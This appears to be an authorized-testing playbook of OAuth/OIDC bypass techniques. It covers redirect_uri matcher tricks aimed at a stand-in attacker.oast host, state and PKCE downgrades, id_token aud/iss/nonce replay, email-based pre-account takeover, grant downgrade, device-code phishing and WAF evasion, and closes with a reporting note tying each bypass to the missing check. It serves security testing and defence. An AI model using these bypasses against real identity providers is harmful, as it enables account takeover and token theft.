# OAuth / OIDC Validation-Bypass Playbook — `godmode-oauth`

Each bypass is tied to the defense it defeats and the observable it leaves. Authorized testing only. OAuth bugs are trust/validation flaws across the three-party dance, not WAF-payload problems.

---

## 1. redirect_uri exact-match bypasses

| IdP matcher | Bypass |
|---|---|
| `startswith(registered)` | append path/query: `/callback/x`, `/callback?x=//attacker.oast` |
| `contains(registered)` | `https://attacker.oast/?x=client.example.com/callback`, fragment `#client.example.com` |
| host substring | suffix `client.example.com.attacker.oast`, userinfo `client.example.com@attacker.oast` |
| regex with unescaped `.` | `clientXexample.com` (X = any char) |
| decode-then-match | `%2f`, `%252f`, `%00`, `\` backslash, scheme-relative `//attacker.oast` |
| one-value parser, multi-value request | duplicate `redirect_uri` params (pollution) |
| exact-match enforced | shift to the **client's** callback: post-callback open redirect / Referer leak |

Leaves: an `/authorize` request whose `redirect_uri` doesn't exactly match the registered set; a code redeemed from an unexpected client/IP.

## 2. state / CSRF protection bypasses

```text
# Apps that only check presence, not binding:
- send a constant/attacker-known state and still complete the flow
- strip state on the return leg
- apps that accept a missing state when the session has a "pending flow" flag
# Linking flows without re-auth: deliver the attacker's callback to the victim's authenticated session.
```

## 3. PKCE enforcement bypasses

```text
# AS doesn't bind challenge<->verifier:
- authorize WITHOUT code_challenge, redeem WITH any code_verifier         -> downgrade
- authorize WITH S256, redeem with code_challenge_method=plain            -> method downgrade
- send code_verifier == the literal code_challenge when method=plain accepted
# Public client that also accepts client_secret -> skip PKCE via the confidential path.
```

## 4. id_token validation bypasses (OIDC)

```text
# Missing aud check: replay a token minted for an attacker-controlled client at the target.
# Missing iss check: present a token from the attacker's own IdP.
# alg confusion / alg:none / jku/kid injection -> godmode-jwt bypasses.md.
# nonce not checked -> replay a captured id_token.
# multiple audiences + no azp check -> token for a sibling client accepted.
```

## 5. Email-trust / account-linking bypasses

```text
# email_verified ignored: register victim@target at an IdP that lets you skip verification.
# Auto-merge on matching email: create the local account first (pre-ATO), let the victim's social login merge.
# Case/alias normalization: VICTIM@target, victim+x@target, dotted gmail all collapse to one account.
```

## 6. Flow / grant downgrade

```text
# Force implicit (response_type=token / id_token) where still supported -> token in fragment.
# Downgrade response_mode form_post -> query/fragment to expose credentials in the URL.
# Device-code / CIBA where interactive flows are hardened -> phish user_code, poll token endpoint.
```

## 7. Transport-layer (getting past a front proxy)

```text
# A WAF rarely models OAuth semantics; if it blocks on redirect_uri values:
- URL/double-URL-encode the host portion; use scheme-relative // ; move the param between query and body
- parameter pollution so the WAF inspects one copy and the IdP uses the other
```

## Detection note (for the report)
Tie the working bypass to the missing check: redirect_uri not exact-matched, PKCE challenge/verifier unbound, id_token aud/iss/nonce unvalidated, state absent, email_verified ignored. The silent code/token delivery to your collaborator *is* the finding — capture one successful exchange or one authenticated read between two test accounts, then redact the live token.
